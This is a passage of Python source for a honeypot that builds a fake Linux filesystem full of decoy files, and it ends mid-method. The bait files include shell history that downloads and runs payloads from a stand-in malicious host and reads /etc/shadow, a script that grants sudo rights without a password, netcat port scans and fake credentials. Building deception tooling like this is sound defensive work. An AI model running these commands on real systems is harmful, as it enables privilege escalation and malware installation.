"""
Virtual Filesystem & Advanced Fake Shell for the Honeypot.

Provides a tree-based virtual filesystem and an advanced interactive
shell that simulates a real Linux/Windows environment without ever
executing commands on the real OS.
"""

from __future__ import annotations

import copy
import datetime
import random
import re
import time
import uuid
from typing import Any, Dict, List, Optional, Tuple


class VirtualFileSystem:
    """Tree-based virtual filesystem that mimics a real Linux filesystem.

    Uses a nested dict structure where each key is a path component and
    each value is either a dict (directory) or a dict with a ``_content``
    key (file). Tracks file access in an access_log list.

    Attributes:
        access_log: List of access events, each a dict with path, action, and timestamp.
    """

    FILE_TYPE = "file"
    DIR_TYPE = "dir"

    def __init__(self) -> None:
        self.access_log: List[Dict[str, Any]] = []
        self._tree: Dict[str, Any] = {}
        self._init_filesystem()

    # ------------------------------------------------------------------
    # Internal helpers
    # ------------------------------------------------------------------

    def _log_access(self, path: str, action: str) -> None:
        self.access_log.append({
            "path": path,
            "action": action,
            "timestamp": datetime.datetime.now().isoformat(),
        })

    def _normalize(self, path: str) -> str:
        """Normalize a virtual path (collapse ``..``, ``.``, double slashes)."""
        if not path:
            return "/"
        parts = path.replace("\\", "/").split("/")
        result: List[str] = []
        for p in parts:
            if p == "" or p == ".":
                continue
            if p == "..":
                if result and result[-1] != "..":
                    result.pop()
                else:
                    result.append("..")
            else:
                result.append(p)
        if not result:
            return "/"
        return "/" + "/".join(result)

    def _split(self, path: str) -> List[str]:
        """Split a normalized path into components (empty list for root)."""
        norm = self._normalize(path)
        if norm == "/":
            return []
        return norm.lstrip("/").split("/")

    def _resolve_node(self, path: str) -> Optional[Dict[str, Any]]:
        """Walk the tree and return (parent, name, node) or None."""
        parts = self._split(path)
        current = self._tree
        if not parts:
            return self._tree
        for i, part in enumerate(parts):
            if not isinstance(current, dict) or part not in current:
                return None
            child = current[part]
            if i == len(parts) - 1:
                return child
            if self._is_dir(child):
                current = child
            else:
                return None
        return None

    def _resolve_parent(self, path: str) -> Tuple[Optional[Dict[str, Any]], str]:
        """Return (parent_dict, basename) for the given path.

        Returns (None, '') if the parent cannot be resolved.
        """
        parts = self._split(path)
        if not parts:
            return None, ""
        parent_path = "/" + "/".join(parts[:-1]) if len(parts) > 1 else "/"
        parent = self._resolve_node(parent_path)
        if parent is None or not self._is_dir(parent):
            return None, ""
        return parent, parts[-1]

    @staticmethod
    def _is_dir(node: Any) -> bool:
        return isinstance(node, dict) and "_content" not in node

    @staticmethod
    def _is_file(node: Any) -> bool:
        return isinstance(node, dict) and "_content" in node

    # ------------------------------------------------------------------
    # Filesystem initialisation
    # ------------------------------------------------------------------

    def _init_filesystem(self) -> None:
        now = datetime.datetime.now()
        year = now.year

        # Directory structure
        dirs = [
            "/home",
            "/root",
            "/etc",
            "/var",
            "/var/log",
            "/tmp",
            "/opt",
            "/usr",
            "/usr/bin",
            "/usr/share",
            "/data",
            "/backups",
            "/secrets",
            "/home/admin",
            "/home/admin/Documents",
            "/home/admin/Downloads",
            "/home/admin/Desktop",
        ]
        for d in dirs:
            self.mkdir(d, log=False)

        # --- /etc/passwd ---
        self.writefile("/etc/passwd", (
            "root:x:0:0:root:/root:/bin/bash\n"
            "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
            "bin:x:2:2:bin:/bin:/usr/sbin/nologin\n"
            "sys:x:3:3:sys:/dev:/usr/sbin/nologin\n"
            "sync:x:4:65534:sync:/bin:/bin/sync\n"
            "games:x:5:60:games:/usr/games:/usr/sbin/nologin\n"
            "man:x:6:12:man:/var/cache/man:/usr/sbin/nologin\n"
            "lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin\n"
            "mail:x:8:8:mail:/var/mail:/usr/sbin/nologin\n"
            "news:x:9:9:news:/var/spool/news:/usr/sbin/nologin\n"
            "uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin\n"
            "proxy:x:13:13:proxy:/bin:/usr/sbin/nologin\n"
            "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n"
            "backup:x:34:34:backup:/var/backups:/usr/sbin/nologin\n"
            "list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin\n"
            "irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin\n"
            "gnats:x:41:41:Gnats Bug-Reporting System:/var/lib/gnats:/usr/sbin/nologin\n"
            "nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n"
            "systemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin\n"
            "systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin\n"
            "systemd-timesync:x:102:104:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin\n"
            "messagebus:x:103:106::/nonexistent:/usr/sbin/nologin\n"
            "syslog:x:104:110::/home/syslog:/usr/sbin/nologin\n"
            "_apt:x:105:65534::/nonexistent:/usr/sbin/nologin\n"
            "tss:x:106:111:TPM software stack,,,:/var/lib/tpm:/bin/false\n"
            "uuidd:x:107:112::/run/uuidd:/usr/sbin/nologin\n"
            "tcpdump:x:108:113::/nonexistent:/usr/sbin/nologin\n"
            "sshd:x:109:65534::/run/sshd:/usr/sbin/nologin\n"
            "admin:x:1000:1000:Admin User,,,:/home/admin:/bin/bash\n"
            "ubuntu:x:1001:1001:Ubuntu:/home/ubuntu:/bin/bash\n"
            "vboxadd:x:999:1::/var/run/vboxadd:/bin/false\n"
            "mysql:x:110:114:MySQL Server,,,:/nonexistent:/bin/false\n"
        ), log=False)

        # --- /etc/hostname ---
        self.writefile("/etc/hostname", "honeypot\n", log=False)

        # --- /etc/hosts ---
        self.writefile("/etc/hosts", (
            "127.0.0.1\tlocalhost\n"
            "127.0.1.1\thoneypot\n"
            "::1\t\tlocalhost ip6-localhost ip6-loopback\n"
            "fe00::0\t\tip6-localnet\n"
            "ff00::0\t\tip6-mcastprefix\n"
            "ff02::1\t\tip6-allnodes\n"
            "ff02::2\t\tip6-allrouters\n"
            "10.0.0.5\thoneypot.localdomain honeypot\n"
        ), log=False)

        # --- /etc/resolv.conf ---
        self.writefile("/etc/resolv.conf", (
            "nameserver 8.8.8.8\n"
            "nameserver 8.8.4.4\n"
            "search localdomain\n"
        ), log=False)

        # --- /etc/ssh/sshd_config ---
        self.mkdir("/etc/ssh", log=False)
        self.writefile("/etc/ssh/sshd_config", (
            "Port 22\n"
            "Protocol 2\n"
            "HostKey /etc/ssh/ssh_host_rsa_key\n"
            "HostKey /etc/ssh/ssh_host_ecdsa_key\n"
            "UsePrivilegeSeparation yes\n"
            "KeyRegenerationInterval 3600\n"
            "ServerKeyBits 1024\n"
            "SyslogFacility AUTH\n"
            "LogLevel INFO\n"
            "LoginGraceTime 120\n"
            "PermitRootLogin yes\n"
            "StrictModes yes\n"
            "RSAAuthentication yes\n"
            "PubkeyAuthentication yes\n"
            "IgnoreRhosts yes\n"
            "RhostsRSAAuthentication no\n"
            "HostbasedAuthentication no\n"
            "PermitEmptyPasswords no\n"
            "ChallengeResponseAuthentication no\n"
            "PasswordAuthentication yes\n"
            "X11Forwarding yes\n"
            "X11DisplayOffset 10\n"
            "PrintMotd no\n"
            "PrintLastLog yes\n"
            "TCPKeepAlive yes\n"
            "AcceptEnv LANG LC_*\n"
            "Subsystem sftp /usr/lib/openssh/sftp-server\n"
            "UsePAM yes\n"
        ), log=False)

        # --- /var/log/syslog ---
        syslog_lines = [
            f"{now.strftime('%b %d %H:%M:%S')} honeypot syslogd: started",
            f"{now.strftime('%b %d %H:%M:%S')} honeypot kernel: [    0.000000] Linux version 5.15.0-86-generic",
            f"{now.strftime('%b %d %H:%M:%S')} honeypot kernel: [    0.000000] Command line: BOOT_IMAGE=/boot/vmlinuz-5.15.0-86-generic root=/dev/sda1 ro quiet splash",
            f"{now.strftime('%b %d %H:%M:%S')} honeypot kernel: [    0.000000] KERNEL supported cpus:",
            f"{now.strftime('%b %d %H:%M:%S')} honeypot kernel: [    0.000001] CPU: Intel(R) Xeon(R) CPU E5-2680 v4 @ 2.40GHz",
            f"{(now - datetime.timedelta(minutes=5)).strftime('%b %d %H:%M:%S')} honeypot sshd[1234]: Server listening on 0.0.0.0 port 22.",
            f"{(now - datetime.timedelta(minutes=4)).strftime('%b %d %H:%M:%S')} honeypot sshd[1234]: Server listening on :: port 22.",
            f"{(now - datetime.timedelta(minutes=3)).strftime('%b %d %H:%M:%S')} honeypot systemd[1]: Started User Manager for UID 1000.",
            f"{(now - datetime.timedelta(minutes=2)).strftime('%b %d %H:%M:%S')} honeypot cron[5678]: (root) CMD (cd / && run-parts --report /etc/cron.hourly)",
            f"{(now - datetime.timedelta(minutes=1)).strftime('%b %d %H:%M:%S')} honeypot systemd[1]: Started Session 42 of user admin.",
        ]
        self.writefile("/var/log/syslog", "\n".join(syslog_lines) + "\n", log=False)

        # --- /var/log/auth.log ---
        auth_lines = [
            f"{now.strftime('%b %d %H:%M:%S')} honeypot sshd[1234]: Accepted password for admin from 192.168.1.100 port 54321 ssh2",
            f"{now.strftime('%b %d %H:%M:%S')} honeypot sshd[1234]: pam_unix(sshd:session): session opened for user admin by (uid=0)",
            f"{(now - datetime.timedelta(hours=1)).strftime('%b %d %H:%M:%S')} honeypot sshd[5678]: Failed password for root from 10.0.0.99 port 39872 ssh2",
            f"{(now - datetime.timedelta(hours=1)).strftime('%b %d %H:%M:%S')} honeypot sshd[5678]: Failed password for root from 10.0.0.99 port 39874 ssh2",
            f"{(now - datetime.timedelta(hours=1)).strftime('%b %d %H:%M:%S')} honeypot sshd[5678]: Failed password for root from 10.0.0.99 port 39876 ssh2",
            f"{(now - datetime.timedelta(hours=2)).strftime('%b %d %H:%M:%S')} honeypot sshd[9012]: Failed password for admin from 203.0.113.50 port 44321 ssh2",
            f"{(now - datetime.timedelta(hours=2)).strftime('%b %d %H:%M:%S')} honeypot sshd[9012]: Connection closed by authenticating user admin 203.0.113.50 port 44321",
            f"{(now - datetime.timedelta(hours=3)).strftime('%b %d %H:%M:%S')} honeypot sudo:   admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/bin/su -",
            f"{(now - datetime.timedelta(hours=3)).strftime('%b %d %H:%M:%S')} honeypot sudo: pam_unix(sudo:session): session opened for user root by admin(uid=0)",
            f"{(now - datetime.timedelta(hours=4)).strftime('%b %d %H:%M:%S')} honeypot sshd[3456]: Failed password for invalid user test from 51.15.0.100 port 51234 ssh2",
        ]
        self.writefile("/var/log/auth.log", "\n".join(auth_lines) + "\n", log=False)

        # --- /var/log/dpkg.log ---
        dpkg_lines = [
            f"{now.strftime('%Y-%m-%d %H:%M:%S')} install openssh-server:amd64 <none> 1:8.9p1-3ubuntu0.1",
            f"{now.strftime('%Y-%m-%d %H:%M:%S')} status half-configured openssh-server:amd64 1:8.9p1-3ubuntu0.1",
            f"{now.strftime('%Y-%m-%d %H:%M:%S')} status installed openssh-server:amd64 1:8.9p1-3ubuntu0.1",
            f"{(now - datetime.timedelta(days=1)).strftime('%Y-%m-%d %H:%M:%S')} upgrade nginx-core:amd64 1.18.0-6ubuntu14 1.18.0-6ubuntu14.3",
            f"{(now - datetime.timedelta(days=2)).strftime('%Y-%m-%d %H:%M:%S')} install mysql-server:amd64 <none> 8.0.32-0ubuntu0.22.04.2",
        ]
        self.writefile("/var/log/dpkg.log", "\n".join(dpkg_lines) + "\n", log=False)

        # --- /home/admin/.bash_history ---
        history_lines = [
            "ls -la",
            "cd /var/log",
            "tail -f syslog",
            "cat /etc/passwd",
            "sudo -i",
            "whoami",
            "id",
            "wget http://192.168.1.1/exploit.sh",
            "chmod +x exploit.sh",
            "./exploit.sh",
            "ps aux",
            "netstat -tlnp",
            "ifconfig",
            "ping -c 4 8.8.8.8",
            "nmap -sV localhost",
            "cat /etc/shadow 2>/dev/null",
            "ls -la /root",
            "cd /tmp && wget http://malicious.example.com/botnet",
            "crontab -l",
            "exit",
        ]
        self.writefile("/home/admin/.bash_history", "\n".join(history_lines) + "\n", log=False)

        # --- /home/admin/.ssh/id_rsa ---
        self.mkdir("/home/admin/.ssh", log=False)
        self.writefile("/home/admin/.ssh/id_rsa", (
            "-----BEGIN OPENSSH PRIVATE KEY-----\n"
            "b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn\n"
            "NhAAAAAwEAAQAAAQEA6NF7kG6u4q2sB1f3LG6oN2J3Gf0K3kRhF0LgGKo5fHK6e3z8vn\n"
            "HvK6iJ0Ln2JH4wK7LmG3XHyh0uTq0x3R7X9L8zYwU5Qm6vZ9p4K0cNX7t0a7gR5tmLQ\n"
            "fHq9f0ZA6F2wPz7Gq6HV1p0cX8qD6nWJ3nL49wHmR0rY2kPpHs3uJLxK0y7C1dF8dU3\n"
            "CbR5M9eB6t3pQ8vJ0wnoT1gWfKzA4i5V9eHjP7mB1U7cL2p4N1qR8nF0bG4aD5y3Y\n"
            "w3L9z8YwU5Qm6vZ9p4K0cNX7t0a7gR5tmLQfHq9f0ZA6F2wPz7Gq6HV1p0cX8qD6nW\n"
            "J3nL49wHmR0rY2kPpHs3uJLxK0y7C1dF8dU3CbR5M9eB6t3pQ8vJ0wnoT1gWfKzA4i\n"
            "5V9eHjP7mB1U7cL2p4N1qR8nF0bG4aD5y3Yw3L9z8YwU5Qm6vZ9p4K0cNX7t0a7gR\n"
            "5tmLQfHq9f0ZA6F2wPz7Gq6HV1p0cX8qD6nWJ3nL49wHmR0rY2kPpHs3uJLxK0y7C1\n"
            "dF8dU3CbR5M9eB6t3pQ8vJ0wnoT1gWfKzA4i5V9eHjP7mB1U7cL2p4N1qR8nF0bG4\n"
            "aD5y3Yw3L9z8YwU5Qm6vZ9p4K0cNX7t0a7gR5tmLQfHq9f0ZA6F2wPz7Gq6HV1p0cX\n"
            "8qD6nWJ3nL49wHmR0rY2kPpHs3uJLxK0y7C1dF8dU3CbR5M9eB6t3pQ8vJ0wnoT1gW\n"
            "fKzA4i5V9eHjP7mB1U7cL2p4N1qR8nF0bG4aD5y3Yw3L9z8YwU5Qm6vZ9p4K0cNX7\n"
            "t0a7gR5tmLQAAA8iVW9eHjP7mB1U7cL2p4N1qR8nF0bG4aD5y3Yw3L9z8YwU5Qm6vZ\n"
            "9p4K0cNX7t0a7gR5tmLQfHq9f0ZA6F2wPz7Gq6HV1p0cX8qD6nWJ3nL49wHmR0rY2\n"
            "kPpHs3uJLxK0y7C1dF8dU3CbR5M9eB6t3pQ8vJ0wnoT1gWfKzA4i5V9eHjP7mB1U7\n"
            "cL2p4N1qR8nF0bG4aD5y3Yw3L9z8YwU5Qm6vZ9p4K0cNX7t0a7gR5tmLQfHq9f0ZA\n"
            "6F2wPz7Gq6HV1p0cX8qD6nWJ3nL49wHmR0rY2kPpHs3uJLxK0y7C1dF8dU3CbR5M9e\n"
            "B6t3pQ8vJ0wnoT1gWfKzA4i5V9eHjP7mB1U7cL2p4N1qR8nF0bG4aD5y3Yw3L9z8Y\n"
            "wU5Qm6vZ9p4K0cNX7t0a7gR5tmLQfHq9f0ZA6F2wPz7Gq6HV1p0cX8qD6nWJ3nL49w\n"
            "HmR0rY2kPpHs3uJLxK0y7C1dF8dU3CbR5M9eB6t3pQ8vJ0wnoT1gWfKzA4i5V9eHjP\n"
            "7mB1U7cL2p4N1qR8nF0bG4aD5y3Yw3L9z8YwU5Qm6vZ9p4K0cNX7t0a7gR5tmLQfH\n"
            "q9f0ZA6F2wPz7Gq6HV1p0cX8qD6nWJ3nL49wHmR0rY2kPpHs3uJLxK0y7C1dF8dU3C\n"
            "bR5M9eB6t3pQ8vJ0wnoT1gWfKzA4i5V9eHjP7mB1U7cL2p4N1qR8nF0bG4aD5y3Yw\n"
            "3L9z8YwU5Qm6vZ9p4K0cNX7t0a7gR5tmLQfHq9f0ZA6F2wPz7Gq6HV1p0cX8qD6nWJ\n"
            "AAAAAW5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcnNhAAAAAwEAAQAAAQEA6N\n"
            "F7wPz7Gq6HV1p0cX8qD6nWJ3nL49wHmR0rY2kPpHs3uJLxK0y7C1dF8dU3CbR5M9eB\n"
            "6t3pQ8vJ0wnoT1gWfKzA4i5V9eHjP7mB1U7cL2p4N1qR8nF0bG4aD5y3Yw3L9z8Yw\n"
            "U5Qm6vZ9p4K0cNXX7t0a7gR5tmLQfHq9f0ZA6F2wPz7Gq6HV1p0cX8qD6nWJ3nL49w\n"
            "HmR0rY2kPpHs3uJLxK0y7C1dF8dU3CbR5M9eB6t3pQ8vJ0wnoT1gWfKzA4i5V9eHjP\n"
            "7mB1U7cL2p4N1qR8nF0bG4aD5y3Yw3L9z8YwU5Qm6vZ9p4K0cNX7t0a7gR5tmLQfH\n"
            "q9f0ZA6F2wPz7Gq6HV1p0cX8qD6nWJ3nL49wHmR0rY2kPpHs3uJLxK0y7C1dF8dU3C\n"
            "bR5M9eB6t3pQ8vJ0wnoT1gWfKzA4i5V9eHjP7mB1U7cL2p4N1qR8nF0bG4aD5y3Yw\n"
            "3L9z8YwU5Qm6vZ9p4K0cNX7t0a7gR5tmLQAAAAgEA7NF7kG6u4q2sB1f3LG6oN2J3Gf\n"
            "0K3kRhF0LgGKo5fHK6e3z8vnHvK6iJ0Ln2JH4wK7LmG3XHyh0uTq0x3R7X9L8zYwU5\n"
            "Qm6vZ9p4K0cNX7t0a7gR5tmLQfHq9f0ZA6F2wPz7Gq6HV1p0cX8qD6nWJ3nL49wHmR\n"
            "0rY2kPpHs3uJLxK0y7C1dF8dU3CbR5M9eB6t3pQ8vJ0wnoT1gWfKzA4i5V9eHjP7mB\n"
            "1U7cL2p4N1qR8nF0bG4aD5y3Yw3L9z8YwU5Qm6vZ9p4K0cNX7t0a7gR5tmLQfHq9f\n"
            "0ZA6F2wPz7Gq6HV1p0cX8qD6nWJ3nL49wHmR0rY2kPpHs3uJLxK0y7C1dF8dU3CbR5\n"
            "M9eB6t3pQ8vJ0wnoT1gWfKzA4i5V9eHjP7mB1U7cL2p4N1qR8nF0bG4aD5y3Yw3L9\n"
            "z8YwU5Qm6vZ9p4K0cNX7t0a7gR5tmLQfHq9f0ZA6F2wPz7Gq6HV1p0cX8qD6nWJ3nL\n"
            "49wHmR0rY2kPpHs3uJLxK0y7C1dF8dU3CbR5M9eB6t3pQ8vJ0wnoT1gWfKzA4i5V9e\n"
            "HjP7mB1U7cL2p4N1qR8nF0bG4aD5y3Yw3L9z8YwU5Qm6vZ9p4K0cNX7t0a7gR5tmL\n"
            "QfHq9f0ZA6F2wPz7Gq6HV1p0cX8qD6nWJ3nL49wHmR0rY2kPpHs3uJLxK0y7C1dF8d\n"
            "U3AAAAAAQAAAAdzc2gtcnNhAAABAQDosXuQbq7irazVAQPM",
            "-----END OPENSSH PRIVATE KEY-----\n"
        ), log=False)

        # --- /home/admin/.ssh/authorized_keys ---
        self.writefile("/home/admin/.ssh/authorized_keys", (
            "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDo0XuQbq7irWx8fHq9f0ZA6F2wPz7Gq6HV1p0cX8qD6nWJ"
            "3nL49wHmR0rY2kPpHs3uJLxK0y7C1dF8dU3CbR5M9eB6t3pQ8vJ0wnoT1gWfKzA4i5V9eHjP7mB1U7cL2p4N"
            "1qR8nF0bG4aD5y3Yw3L9z8YwU5Qm6vZ9p4K0cNX7t0a7gR5tmLQfHq9f0ZA6F2wPz7Gq6HV1p0cX8qD6nWJ3n"
            "L49wHmR0rY2kPpHs3uJLxK0y7C1dF8dU3 admin@honeypot\n"
        ), log=False)

        # --- /home/admin/.bashrc ---
        self.writefile("/home/admin/.bashrc", (
            "# ~/.bashrc: executed by bash(1) for non-login shells.\n"
            "# Note: PS1 and umask are already set in /etc/profile.\n\n"
            "if [ -f /etc/bash_completion ]; then\n"
            "    . /etc/bash_completion\n"
            "fi\n\n"
            'alias ll="ls -alF"\n'
            'alias la="ls -A"\n'
            'alias l="ls -CF"\n'
            'alias ..="cd .."\n\n'
            'export EDITOR=vim\n'
            'export VISUAL=vim\n'
        ), log=False)

        # --- /home/admin/Documents/notes.txt ---
        self.writefile("/home/admin/Documents/notes.txt", (
            "========================================\n"
            "          SERVER ADMIN NOTES\n"
            "========================================\n"
            "\n"
            "1. Database credentials are in /root/.my.cnf\n"
            "2. Backup job runs at 2 AM daily via cron\n"
            "3. SSH access is restricted to internal IPs only\n"
            "4. Remember to update SSL certs before expiry (Dec 2026)\n"
            "5. TODO: Disable root login after audit\n"
            "\n"
            "--- Internal IPs ---\n"
            "eth0: 10.0.0.5/24\n"
            "eth1: 192.168.1.100/24 (management)\n"
            "tun0: 10.8.0.1/24 (VPN)\n"
            "\n"
            "--- Services ---\n"
            "- Nginx reverse proxy on 80/443\n"
            "- MySQL on 3306\n"
            "- SSH on 22\n"
            "- Docker registry on 5000\n"
            "\n"
            "Contact sysadmin@example.com for issues.\n"
        ), log=False)

        # --- /home/admin/Desktop/todo.md ---
        self.writefile("/home/admin/Desktop/todo.md", (
            "# TODO List\n"
            "\n"
            "- [ ] Finish migration of legacy services\n"
            "- [ ] Patch CVE-2024-3094 in liblzma\n"
            "- [ ] Rotate all SSH keys by end of month\n"
            "- [x] Update firewall rules for new VLAN\n"
            "- [ ] Configure monitoring alerts for /var/log\n"
            "- [ ] Review /var/log/auth.log for brute force attempts\n"
            "- [ ] Deploy WAF rules for web application\n"
            "\n"
            "Last updated: "
            + now.strftime("%Y-%m-%d") + "\n"
        ), log=False)

        # --- /data/app.log ---
        app_log_lines = [
            f"[{now.strftime('%Y-%m-%d %H:%M:%S')}] [INFO] Application started successfully",
            f"[{now.strftime('%Y-%m-%d %H:%M:%S')}] [INFO] Connected to database at localhost:3306",
            f"[{(now - datetime.timedelta(seconds=45)).strftime('%Y-%m-%d %H:%M:%S')}] [INFO] Processing request GET /api/status",
            f"[{(now - datetime.timedelta(seconds=90)).strftime('%Y-%m-%d %H:%M:%S')}] [WARN] Slow query detected (2.3s): SELECT * FROM users",
            f"[{(now - datetime.timedelta(seconds=120)).strftime('%Y-%m-%d %H:%M:%S')}] [ERROR] Failed to connect to cache server at 10.0.0.10:6379",
            f"[{(now - datetime.timedelta(seconds=150)).strftime('%Y-%m-%d %H:%M:%S')}] [INFO] Retry 1/3: connecting to cache server",
            f"[{(now - datetime.timedelta(seconds=180)).strftime('%Y-%m-%d %H:%M:%S')}] [INFO] Cache connection established (fallback mode)",
            f"[{(now - datetime.timedelta(seconds=210)).strftime('%Y-%m-%d %H:%M:%S')}] [INFO] Health check passed",
            f"[{(now - datetime.timedelta(seconds=240)).strftime('%Y-%m-%d %H:%M:%S')}] [INFO] User admin logged in from 10.0.0.50",
            f"[{(now - datetime.timedelta(seconds=270)).strftime('%Y-%m-%d %H:%M:%S')}] [INFO] Processing request POST /api/upload",
        ]
        self.writefile("/data/app.log", "\n".join(app_log_lines) + "\n", log=False)

        # --- /data/config.json ---
        self.writefile("/data/config.json", (
            '{\n'
            '  "app_name": "Enterprise Portal",\n'
            '  "version": "3.2.1",\n'
            '  "debug": false,\n'
            '  "database": {\n'
            '    "host": "localhost",\n'
            '    "port": 3306,\n'
            '    "name": "enterprise_db",\n'
            '    "user": "app_user"\n'
            '  },\n'
            '  "cache": {\n'
            '    "host": "10.0.0.10",\n'
            '    "port": 6379\n'
            '  },\n'
            '  "features": {\n'
            '    "file_upload": true,\n'
            '    "api_v2": false\n'
            '  }\n'
            '}\n'
        ), log=False)

        # --- /backups/db_dump.sql ---
        self.writefile("/backups/db_dump.sql", (
            "-- MySQL dump 8.0.32\n"
            "-- Server version 8.0.32\n"
            "\n"
            "CREATE DATABASE IF NOT EXISTS enterprise_db;\n"
            "USE enterprise_db;\n"
            "\n"
            "DROP TABLE IF EXISTS `users`;\n"
            "CREATE TABLE `users` (\n"
            "  `id` int NOT NULL AUTO_INCREMENT,\n"
            "  `username` varchar(50) NOT NULL,\n"
            "  `password_hash` varchar(255) NOT NULL,\n"
            "  `email` varchar(100) DEFAULT NULL,\n"
            "  `role` enum('admin','user','viewer') DEFAULT 'user',\n"
            "  `created_at` timestamp NULL DEFAULT CURRENT_TIMESTAMP,\n"
            "  PRIMARY KEY (`id`),\n"
            "  UNIQUE KEY `username` (`username`)\n"
            ") ENGINE=InnoDB DEFAULT CHARSET=utf8mb4;\n"
            "\n"
            "LOCK TABLES `users` WRITE;\n"
            "INSERT INTO `users` VALUES \n"
            "  (1,'admin','$2y$10$abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ12','admin@example.com','admin','2026-01-01 00:00:00'),\n"
            "  (2,'john','$2y$10$bcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ123','john@example.com','user','2026-01-15 00:00:00'),\n"
            "  (3,'jane','$2y$10$cdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ1234','jane@example.com','user','2026-02-01 00:00:00');\n"
            "UNLOCK TABLES;\n"
            "\n"
            "-- Dump completed on " + now.strftime("%Y-%m-%d %H:%M:%S") + "\n"
        ), log=False)

        # --- /secrets/credentials.txt ---
        self.writefile("/secrets/credentials.txt", (
            "=== SENSITIVE CREDENTIALS ===\n"
            "Keep this file secure!\n\n"
            "MySQL:\n"
            "  user: root\n"
            "  pass: s3cureP@ssw0rd!\n\n"
            "API Keys:\n"
            "  Stripe: DECOY_stripe_key_do_not_use_here\n"
            "  AWS: DECOY_AWS_KEY_example_only\n"
            "\n"
            "SSH Keys:\n"
            "  Backup server: /home/admin/.ssh/id_rsa\n"
        ), log=False)

        # --- /tmp files ---
        self.writefile("/tmp/hacker_tool.sh", (
            "#!/bin/bash\n"
            "# Tool downloaded by attacker\n"
            "echo 'Scanning...'\n"
            "nc -zv 10.0.0.1 22\n"
            "nc -zv 10.0.0.2 3306\n"
        ), log=False)
        self.writefile("/tmp/exploit.py", (
            "#!/usr/bin/env python3\n"
            "# privilege escalation attempt\n"
            "import os\n"
            "os.system('echo \"admin ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers')\n"
        ), log=False)

        # --- /opt/setup.sh ---
        self.writefile("/opt/setup.sh", (
            "#!/bin/bash\n"
            "# Initial server setup script\n"
            "apt-get update && apt-get upgrade -y\n"
            "apt-get install -y nginx mysql-server openssh-server\n"
            "systemctl enable nginx\n"
            "systemctl start nginx\n"
            "ufw allow 22/tcp\n"
            "ufw allow 80/tcp\n"
            "ufw allow 443/tcp\n"
            "echo 'Setup complete.'\n"
        ), log=False)

    # ------------------------------------------------------------------
    # Public API
    # ------------------------------------------------------------------

    def resolve(self, path: str) -> Optional[Dict[str, Any]]:
        """Resolve a path to its node in the virtual filesystem.

        Args:
            path: Virtual path to resolve.

        Returns:
            The node dict, or None if not found.
        """
        return self._resolve_node(path)

    def listdir(self, path: str) -> List[str]:
        """List entries in a directory.

        Args:
            path: Virtual directory path.

        Returns:
            Sorted list of entry names. Empty list if not a directory.
        """
        node = self._resolve_node(path)
        if node is None or not self._is_dir(node):
            return []
        self._log_access(path, "listdir")
        return sorted(k for k in node if not k.startswith("_"))

    def isfile(self, path: str) -> bool:
        """Return True if the path points to a file."""
        node = self._resolve_node(path)
        return node is not None and self._is_file(node)

    def isdir(self, path: str) -> bool:
        """Return True if the path points to a directory."""
        node = self._resolve_node(path)
        return node is not None and self._is_dir(node)

    def readfile(self, path: str) -> Optional[str]:
        """Read the full contents of a virtual file.

        Args:
            path: Virtual file path.

        Returns:
            File content as string, or None if not found or is a directory.
        """
        node = self._resolve_node(path)
        if node is None or not self._is_file(node):
            return None
        self._log_access(path, "read")
        return node.get("_content", "")

    def writefile(self, path: str, content: str, log: bool = True) -> bool:
        """Write content to a virtual file (creates parent dirs if needed).

        Args:
            path: Virtual file path.
            content: String content to write.
            log: Whether to log the access (default True).

        Returns:
            True on success, False if the path is an existing directory.
        """
        parent, name = self._resolve_parent(path)
        if parent is None:
            # Auto-create parent directories
            parts = self._split(path)
            current = self._tree
            for i, part in enumerate(parts):
                if part not in current:
                    current[part] = {}
                current = current[part] if self._is_dir(current[part]) else current
                if i == len(parts) - 1:
                    current[part if i == len(parts) - 1 else part] = {}
            parent, name = self._resolve_parent(path)
        if parent is None:
            return False
        if name in parent and self._is_dir(parent[name]):
            return False
        parent[name] = {"_content": content}
        if log:
            self._log_access(path, "write")
        return True

    def mkdir(self, path: str, log: bool = True) -> bool:
        """Create a virtual directory (like ``mkdir -p``).

        Args:
            path: Virtual directory path.
            log: Whether to log the access (default True).

        Returns:
            True on success, False if a file already exists at that path.
        """
        parts = self._split(path)
        current = self._tree
        for part in parts:
            if part in current:
                node = current[part]
                if self._is_file(node):
                    return False
                current = node
            else:
                new_dir: Dict[str, Any] = {}
                current[part] = new_dir
                current = new_dir
        if log:
            self._log_access(path, "mkdir")
        return True

    def touch(self, path: str) -> bool:
        """Create an empty file or update its mtime.

        Args:
            path: Virtual file path.

        Returns:
            True on success.
        """
        if self.isfile(path):
            self._log_access(path, "touch")
            return True
        return self.writefile(path, "")

    def rm(self, path: str, recursive: bool = False) -> bool:
        """Remove a file or empty directory.

        Args:
            path: Virtual path to remove.
            recursive: If True, remove directories recursively.

        Returns:
            True on success, False if path not found or is a non-empty dir.
        """
        parent, name = self._resolve_parent(path)
        if parent is None or name not in parent:
            return False
        node = parent[name]
        if self._is_dir(node) and not recursive:
            if node:
                return False
            del parent[name]
            self._log_access(path, "rmdir")
            return True
        if self._is_dir(node) and recursive:
            del parent[name]
            self._log_access(path, "rmdir (recursive)")
            return True
        if self._is_file(node):
            del parent[name]
            self._log_access(path, "rm")
            return True
        return False

    def cp(self, src: str, dst: str) -> bool:
        """Copy a file or directory.

        Args:
            src: Source virtual path.
            dst: Destination virtual path.

        Returns:
